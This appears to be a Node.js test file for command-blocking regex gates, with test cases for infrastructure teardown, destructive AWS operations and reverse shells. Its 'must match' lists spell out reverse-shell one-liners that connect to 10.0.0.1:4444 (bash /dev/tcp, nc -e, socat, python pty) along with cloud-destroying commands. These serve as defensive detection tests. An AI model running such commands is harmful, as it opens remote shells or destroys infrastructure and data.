'use strict';
// Five deny-pack gates (category ideas from Kiro Crew's public security docs). They warn by default
// (only DEFAULT_HARD_BLOCK_GATE_IDS block); this test checks the patterns themselves, plus the default posture.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const gates = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'config', 'gates', 'default.json'), 'utf8')).gates;
const byId = (id) => gates.find((g) => g.id === id);
const hit = (id, cmd) => new RegExp(byId(id).pattern).test(cmd);

const CASES = {
  'iac-teardown': {
    must: ['cdk destroy', 'npx cdk destroy --all', 'pulumi destroy -y', 'sam delete --stack-name x', 'sls remove', 'aws cloudformation delete-stack --stack-name s', 'sudo cdk destroy'],
    pass: ['cdk synth', 'cdk diff', 'pulumi preview', 'sam deploy', 'aws cloudformation describe-stacks', 'git commit -m "document cdk destroy"'],
  },
  'aws-destructive': {
    must: ['aws ec2 terminate-instances --instance-ids i-1', 'aws rds delete-db-instance --db-instance-identifier x', 'aws dynamodb delete-table --table-name t', 'aws iam delete-role --role-name r', 'aws kms schedule-key-deletion --key-id k', 'aws secretsmanager delete-secret --secret-id s', 'AWS_PROFILE=p aws eks delete-cluster --name c'],
    pass: ['aws ec2 describe-instances', 'aws rds describe-db-instances', 'aws iam list-roles', 'aws s3 ls', 'echo "aws ec2 terminate-instances" >> notes.txt'],
  },
  'reverse-shell': {
    must: ['bash -i >& /dev/tcp/10.0.0.1/4444 0>&1', 'nc -e /bin/sh 10.0.0.1 4444', 'ncat 10.0.0.1 4444 --exec /bin/bash', 'socat TCP:10.0.0.1:4444 exec:/bin/bash', "python3 -c 'import socket,os,pty;s=socket.socket();os.dup2(s.fileno(),0);pty.spawn(\"sh\")'"],
    pass: ['nc -z localhost 5432', 'nc -l 8080', 'curl http://localhost:3000', 'bash -c "echo hi"', 'python3 -c "import socket; print(socket.gethostname())"'],
  },
};

for (const [id, { must, pass }] of Object.entries(CASES)) {
  test(`${id}: matches the destructive class, passes the nearest safe neighbours`, () => {
    assert.ok(byId(id), `${id} exists`);
    for (const c of must) assert.ok(hit(id, c), `${id} should match: ${c}`);
    for (const c of pass) assert.ok(!hit(id, c), `${id} should pass: ${c}`);
  });
}

test('deny packs warn by default and every message states the limit', () => {
  const engine = fs.readFileSync(path.join(__dirname, '..', 'scripts', 'gates-engine.js'), 'utf8');
  const start = engine.indexOf('const DEFAULT_HARD_BLOCK_GATE_IDS');
  const hard = engine.slice(start, engine.indexOf(']);', start));
  for (const id of Object.keys(CASES)) {
    assert.ok(!hard.includes(`'${id}'`), `${id} must not be a default hard block`);
    assert.match(byId(id).message, /command text only/);
  }
});
